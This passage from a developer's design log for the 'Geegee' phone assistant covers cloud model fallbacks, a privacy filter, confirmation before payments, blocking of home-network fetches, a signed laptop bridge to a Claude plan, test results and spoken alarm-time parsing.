    free API use in 2026 (a card first, or pay per token; GitHub Models was retired on July 30).
    Pollinations' no-account address failed on every fresh request. NVIDIA lists Kimi K3.1 Pro, but its
    page says "API access for this model is not available yet", so the earlier line here that code went
    to it was wrong: it was never called.
  - *Who is asked:* left to itself, the free services in an order that suits the work (hard thinking: Google,
    NVIDIA, OpenRouter first; quick steps: Groq first; the no-account one last). cfg's pick (the Brain page,
    or by saying so) is asked first, with the model he chose for it; when it cannot answer, the free ones
    take over. A service without a key is skipped. One that is out of its allowance rests as long as it
    says (Retry-After), ten minutes when it does not; on a gateway only that model rests. A refused key is
    not tried again until the key changes. A model that is gone, that the key does not cover, or that is
    overloaded just then (a 5xx answer) gives way to the service's next one.
  - *What made free models answer with nothing, or with half an answer* (found Dec 18 on Kilo's models):
    they think before they write and that counts against the token limit. An answer that stopped at its
    limit, with nothing written or in the middle of a sentence, is asked for once more with room (6,000);
    if that fails, what there was of it is kept. No request goes out with less than 800, and a write-up
    gets 6,000 from the start. A model that refuses "temperature" or "max_tokens" is asked once more
    without them.
  - *Its pages* (Geegee's menu, Brain): one tap swaps the service in use; each service's page has its
    allowance, what it does with what is sent, its key (kept encrypted, never shown again), "Test it" (one
    small live question) and every model it lists right now, with a box to find one.
  - *Claude* (`ClaudeWire`): Anthropic's Messages interface, API version 2026-10-21, with an API key from the
    Console, billed per request. **Not cfg's Claude subscription**: Anthropic allows that sign-in only in its
    own apps and in Claude Code ("does not permit third-party developers to offer Claude.ai login into their
    own applications", code.claude.com/docs/en/legal-and-compliance), so none was built. His weekly usage
    can only come through Claude Code itself, on the laptop. The request leaves thinking to the model, asks
    for low effort on quick steps and medium otherwise, gives 16,000 tokens of room, and for Sonnet, Opus and
    Fable lets Anthropic re-run a request its safety check declined on the model it recommends. It is a
    plain web request, not Anthropic's Java library: that is a 40 MB JVM package with no stated Android
    support.
  - Nothing free equals the newest GPT: Gemini Helium is about one step behind it.
- **Decides:** rules first, in this order: the conductor's own answers, memory and projects, the phone's tools
  (where the app, music and video rules are), then a job. A model never decides whether something is sent.
- **Source:** the phone itself, the web (search words and public page addresses only), and the free services
  that are switched on.
- **Fallbacks:** no brain ready (switch off, no key, all out of their allowance, or nothing reachable): the phone's model
  answers in the same turn, as before. A job that cannot be done says so ("That didn't work …"). A phone job
  left running when the app closes is marked failed at the next start.
- **Needs yes:** opening an app, music, a video and a link are tier A. Buying opens a page only after a yes;
  paying is always cfg's own tap or his yes. In a task inside an app, a tap on anything that pays, orders,
  sends or deletes stops the job and asks ("Tap "Place order" in Chrome?"): the card's Allow or a spoken yes
  within a minute lets it go on, and no, or five minutes of silence, leaves it untapped. It never types into
  a password box.
- **Privacy** (`Private`, house rule 3): everything a model service would be sent, free or paid, passes one screen first.
  Text with a secret, an email address, a phone number, a street address, the name of someone in cfg's contacts
  or in Geegee's memory, or his own life ("my wife", "my doctor", "my salary", "I feel …") is never sent: the
  phone's model takes it. Memory lines given to a job pass the same screen, and "cfg" goes out as "the user".
  A contact whose name is an everyday word ("Home", "Work", a shop) does not make every sentence personal; a
  shop's whole name and people's first names do. Text read on the web for a job is public and is not held
  back for the phone number on a shop's page; the app's own fixed instructions are not screened either. The
  spoken conversation itself stays on the phone.
- **What the brain may see of the screen** (`ScreenSight`, cfg's choice in Brain): *public apps only* (browser,
  shopping, YouTube, music, maps, settings; where it starts), *everything but private apps*, or *no screen
  reading*. Messages, mail, passwords, wallet and banking are never shown to it, whatever the choice; a task
  that strays into such an app stops there.
- **Also fixed:** web search read DuckDuckGo's "html" page, which answers a program with a bot check since
  December (every search came back empty); it now reads the "lite" page. The rule table heard nothing after
  "hey Geegee" (it stripped "geeg" and left "ee, …").
- **On the N30, Dec 18** (recorded questions; the no-account service, model Nemotron 3 Ultra):
  - "Pull up YouTube for me" (the phone shows it as "yt"), "take me to settings", "open my email", "open
    Discord" opened the app; "play some music" and "open music and play Kanye West" played in the music app;
    "look up how to change a flat tire on YouTube" played a 4-minute how-to; the call went on behind them.
  - "Find me the best budget phone for my phone swarm": acknowledged at once, done in 70 s (plan 13 s, five
    pages read, write-up 44 s). The answer named a phone with its price and memory, tied it to the swarm's
    needs from the saved note (a 2B or 4B model in llama-server, a bootloader that unlocks for Magisk), gave
    two other options, said what it could not confirm, and listed its sources. "What did you find" read it,
    "open it" opened the page in Chrome, "buy it for me" asked and opened the page on "yes".
  - A task inside Chrome ("open Chrome and search for the best cheap phones") was taken as a job and made its
    first move (25 s for the step), then the model answered with nothing and the job said so. With this model
    a task of several steps is slow and unreliable; the stronger free models need a key. Not run with one.
- **From the laptop, Dec 18, afternoon** (the app's own brain and web client asking the real service,
  `CloudBrainLiveCheck`; cfg was using the phone, so nothing was run on its screen):
  - Kilo listed 11 free chat models, and each answered a test question through the brain's own test (0.4 to
    3.2 s). A job-sized question came back for every kind of work in 3 to 7 s (Nemotron 3 Ultra), and with
    Glyph Cluster picked in 10 s.
  - The two steps of the Chrome task that stopped in the morning, sent to six of those models with the same
    rules and a 1,000-token limit: Nemotron 3 Ultra, Glyph Cluster, Nemotron 3.5 Super VL and Solar Mini
    answered both with a valid action in 1 to 7 s. Nemotron 3.5 Lightning answered neither and Flint only the
    first: both stopped at the limit with nothing written, which is the morning's "200 but empty". That is
    what the second try with room is for; it has not yet been seen to rescue a step on the phone.
  - No service with a key has answered: there was no key. Each one's address answers a made-up key with
    "unauthorized" (Google: "Please pass a valid API key"), so the addresses are right; the model names for
    Google, Groq, Cohere, Z.ai, Cloudflare and DeepSeek are from their own pages and could not be listed
    without a key. Claude's request and answer shapes are tested against the documented ones only.
- **On the N30, Dec 18, afternoon** (typed, no call; while the phone lay untouched, under the laptop's job lock):
  - The Brain page and Kilo's page opened; "Test it" answered in 1.9 s; Kilo's models were listed.
  - "which brain are you using": "It's on automatic ... Right now that starts with Kilo. Talking stays with the
    phone's own model." "next model": "Now on Kilo, model nvidia/nemotron-3-ultra-550b-a55b:free." "set the
    brain to automatic" went back.
  - "find me the best budget phone under 200 dollars" was done in 53 s (plan 7 s, write-up 37 s). Two things
    were wrong on the screen and are fixed: the result's card was not in the thread at all, only the two spoken
    sentences and an "Open the result" button (the thread took only laptop job links for a job's; a phone job is
    "p" and a time), and the write-up itself stopped in the middle of a sentence ("... unlocking via O") at its
    2,400-token limit. With the fix installed the same result showed whole under its line, sources and "Written
    by nvidia/nemotron-3-ultra-550b-a55b:free at Kilo" included. The longer limit was checked from the laptop
    against the real service (an answer that stopped at 800 was asked for again and came back whole, 76 s),
    not yet on the phone with a new job. That check also met a model answering 503 for a minute, which then
    failed the whole job; now the service's next model is asked.
  - Nothing was spoken to it this time, and no task inside another app was run.
- **The public web only** (1.0): a page for a job is never fetched from inside cfg's home network, whether
  the address is written out ("http://192.168.1.1/"), reached by a redirect, or behind a name. What is there
  (the router's page, the laptop's Geeg app, this phone) is his, and reading it would hand it to a model
  service. `PublicDns` refuses a name that turns into a home, private or Tailscale address; `PublicOnly`
  checks where each connection really went before a word of the request is sent, because an address written
  as numbers is never looked up. The first version checked names only and a test caught it.
- **Claude on cfg's plan, through the laptop** (cfg, Dec 18: "claude login so i can use my weekly usage through
  geeg", then "Yes for everything" when told it can only go through Claude Code on the laptop):
  - **Say:** "use my Claude plan as your brain", "switch your brain to my subscription", "use the laptop as your
    brain". "Use Claude as your brain" means the plan once it is linked; "the Claude API" is the key that bills.
    "Use the sonnet model", "use opus", "use fable" and "next model" pick its model. Or tap **Claude plan**
    under Brain.
  - **Why it is built this way:** Anthropic's terms (code.claude.com/docs/en/legal-and-compliance, read Dec 18)
    let a subscriber sign in with a plan in its own apps and in "the unmodified Claude Code binary", and do not
    let another app offer that sign-in or pass requests through plan credentials for its users. So Geegee never
    holds the plan's sign-in. A small service on the laptop (`laptop/geegee/claude_plan.py`, installed in
    `C:\Geeg\geegee\service`, started hidden at logon from the Startup folder) asks the Claude Code that cfg
    signed in there, the way the laptop app's helm has since Dec 16: `claude -p`, one turn, no tools, no
    connectors, no settings, nothing saved, an empty folder, the question on standard input. The terms page does
    not speak about a person's own program driving Claude Code this way; it says the plans' limits "assume
    ordinary, individual usage". The headless page says `--bare` "will become the default for `-p`" and that
    bare mode does not use the plan sign-in: when that lands, the service's flags need the switch back.
  - **Only the plan:** the service has no code that reads an API key, gives Claude Code none, strips every
    `ANTHROPIC_*` and `CLAUDE*` variable from its surroundings, and checks `claude auth status`: any sign-in
    but the plan stops it. Nothing is billed anywhere.
  - **Builds keep their share:** after an answer it looks at the limits that request itself counted against.
    The week's window at 85% rests every model for half an hour at a time; a model's own limit at 85% rests
    only that model. (Seen Dec 18: the week at 58%, and Fable 5.2's own weekly limit at 85%, which the plan
    reports with every Sonnet, Opus and Haiku answer as somebody else's. Counting it, as the laptop app's helm
    does, would have had the plan step back for everything.) Geegee then asks the plan's next model, and after
    that the free services, and the page says why. The share is `handover_at` in
    `C:\Geeg\geegee\claude-plan.json`.
  - **Who may ask the service:** only a phone that holds its token, and the token never travels. The phone
    first sends a random number and goes on only when the answer proves the laptop holds the same token, so a
    stranger's device at the laptop's address on another network gets no question. Every request carries a
    time, a number used once and a signature over method, path and body; every answer is signed too. It
    listens on the USB cable's port (kept open with `adb reverse tcp:8780`) and on the laptop's home address.
  - **On the phone:** `BrainProvider.PLAN` ("Claude plan"), reached through `HomeHttp` (`agent/Home.kt`), cable
    first, then home Wi-Fi. It is asked only when cfg picked it, like a service that bills. Sonnet 5.5 for
    thinking and code, Haiku 5.5 for quick steps, Opus 5.5 second; Fable 5.2 when he picks it. Not at home, or
    the laptop off: known within about two seconds, the free services answer, and the laptop is looked for
    again a minute later. The privacy screen runs before anything goes, as for every service.
  - **When the router moves the laptop:** over Wi-Fi the laptop is asked for under one fixed name,
    `geegee-laptop.local`, which is in no name service: the app itself decides which address it stands for (the
    one in the link), so plain HTTP is allowed to that name only and a new address needs no new build. The
    service says where the laptop is today in its signed answers, and the link moves with it: at app start and
    whenever its page is opened, over whichever way still works (the cable, say). On Dec 18 the laptop went
    from 192.168.1.7 to 192.168.1.30 by itself.
  - **Linking:** `tools\geegee-claude-link.ps1` on the laptop with the phone on the cable: it installs and
    starts the service and leaves the link in Geegee's own folder, where the app saves it encrypted and deletes
    the file. `-Status` says how the service is, `-Remove` takes it out again; "Unlink" on its page removes the
    phone's half.
  - **Measured, Dec 18, evening:**
    - From the laptop, through the service: Haiku, Sonnet, Opus and Fable each answered a one-word question in 2
      to 5 s. The app's own client (`CloudBrainLiveCheck` with the link as `GEEGEE_KEY_PLAN`) read the service's
      line and models and got a Sonnet answer in 3.2 s.
    - A question that brings no system text made Claude Code read its own instructions, 3,842 tokens; with one
      it reads about 640. The service now adds one plain line where none came.
    - On the N30 (typed, no call, the phone untouched, under the lock): the page showed the link and "This week's
      usage is at 61%"; "Test it" answered in 2.0 s (Haiku); "find me the best wireless earbuds under 50
      dollars" came back in 22 s, written by claude-sonnet-5-5, with two reviewers' prices set against each
      other (the same kind of job took a no-account model 53 s that afternoon). "Open Chrome and search for the
      best cheap phones" was done in three steps and about 25 s ("Searched Google ... the results page is open
      in Chrome"); the no-account models had stopped on that task in the morning. A first try of it that evening
      was spoiled by the check itself: its Back key closed Chrome.
    - That write-up also talked about saved notes that had nothing to do with earbuds ("your saved notes only
      show failed attempts to open apps and search"). Two fixes: a note now goes along only when it shares a
      telling word with the task (`Researcher.bearsOn`), and the writer is told to write nothing about notes
      that do not bear on the choice. The new wording left them out twice out of twice from the laptop; a first,
      weaker wording had not. With that build on the N30, "find me the best portable charger under 30 dollars"
      came back in 26 s from Sonnet with no word about notes.
    - Over the home Wi-Fi: with the cable's port taken away, the page still read the laptop's line and "Test it"
      answered in 2.3 s; the service's log marks that question and the job's as `via=wifi`. The app stays on the
      route that last answered, so it stayed on Wi-Fi when the cable's port came back.
    - Not checked: anything spoken; the plan stepping back at 85% for real (unit tests only: the week stood at 58
      to 63%); the phone on Wi-Fi with the cable unplugged for good (the port was taken away, not the cable).
  - **Remove:** `tools\geegee-claude-link.ps1 -Remove`, delete `C:\Geeg\geegee`, `laptop/geegee`,
    `agent/Home.kt`, the `PLAN` entry and the `home` lines in `CloudBrain`, `BrainSwitch` and `DotBrain`.
- **Remove:** switch `agent` off; delete `app.geeg.agent`, its rules in `ToolRules`, its lines in `PhoneTools`,
  `AppContainer` and `DotConductor`, and the Brain page.
- **Tests:** `AppAskTest`, `AgentRulesTest`, `AgentToolsTest`, `MusicPickTest`, `YouTubeTest`, `WebSearchLiteTest`,
  `PrivateTest`, `PublicDnsTest`, `CloudBrainTest`, `PlanBrainTest`, `HomeTest`, `ClaudeWireTest`, `BrainSwitchTest`, `OkBrainHttpTest`, `DotBrainTest`, `ResearcherTest`,
  `PagesTest`, `PhoneJobsTest`, `ScreenAgentTest`, `ScreenSightTest`, `RememberFileTest`, and the new cases in
  `ConductorTest` and `DotScreenTest`. Spoken on the N30: `tools\n30-calltest.ps1 -Set agent -Package app.geegee`
  (and `-Set research`). Two more only run when asked for: `CloudBrainLiveCheck` asks the real services from the
  laptop (`GEEGEE_LIVE=1`; a key as `GEEGEE_KEY_<NAME>` checks a keyed one), and `DotShots` draws the screens at
  the N30's size into `app\build\shots` (`GEEGEE_SHOTS=1`). `tools\n30-ui.py` taps, types and takes pictures
  on the phone itself; it takes the screen, so not while cfg is using it.

## 23. Times said in words — "wake me up at seven tomorrow morning", "a timer for half an hour" (Geegee 1.0)

The audit of the 0.5 commands left one gap open: "number words in the alarm rule". A recogniser often writes a
time as it was said, and until now "wake me up at six thirty" set nothing while "wake me up at 6:30" did. Closed
for Geegee 1.0 (cfg, Dec 18: "all the changes YOU deem necessary"), by code, no model.

- **Say:** "wake me up at six thirty", "set an alarm for seven", "alarm at quarter past eight", "wake me at
  quarter to nine", "set an alarm for 7 a.m.", "wake me up at seven o'clock", "set an alarm for noon", "wake me at
  midnight", "wake me up at seven tomorrow morning", "set an alarm for nine tonight", "alarm for three in the
  afternoon", "set a timer for twenty five minutes", "a timer for half an hour", "set a timer for an hour and a
  half", "two and a half minutes".
- **Logic:** `NumberWords.digits` turns number words into the digits the rules already read ("six thirty" to
  "6:30", "quarter past eight" to "8:15", "twenty five" to "25", "half an hour" to "30 minutes"). `ToolRules`
  runs it only when the timer and alarm rules found nothing, and tries only those rules on the rewritten text,
  so every other sentence with a number word goes where it went before ("play one more song", "call the three
  of them"). A word means exactly what its digits mean: am and pm, a bare hour on the 24-hour clock, the units.
- **Also new in the alarm rule:** "a.m." and "p.m." with dots or a space; "o'clock"; "noon", "midday",
  "midnight"; the opening "alarm at" or "alarm for"; minutes over 59 set nothing.
- **Day words:** the phone's alarm always rings the next time the clock shows that time, so only words that
  agree with that are taken: tomorrow, this or tomorrow morning, afternoon, evening, tonight, at night.
  "Morning" makes a bare 1 to 11 am; afternoon, evening, night and tonight make it pm. A day the alarm cannot
  keep sets nothing rather than the wrong day: "on Friday", "next week", "every day", "the day after tomorrow".
  So does a half of the day that disagrees ("7 pm in the morning").
- **Not taken:** a label for an alarm (the rule never had one); "N and a half seconds" (the timer counts whole
  seconds); questions about alarms ("is my alarm set") go where they went before.
- **Remove:** delete `tools/NumberWords.kt` and the rule after the timer and alarm rules in `ToolRules`; the
  alarm rule's wider pattern can stay.
- **Tests:** `SpokenNumberTimesTest` in `CommandGapsTest.kt` (12 tests: each phrase against its plain form, the
  sentences that must not become an alarm or timer, the days that set nothing).
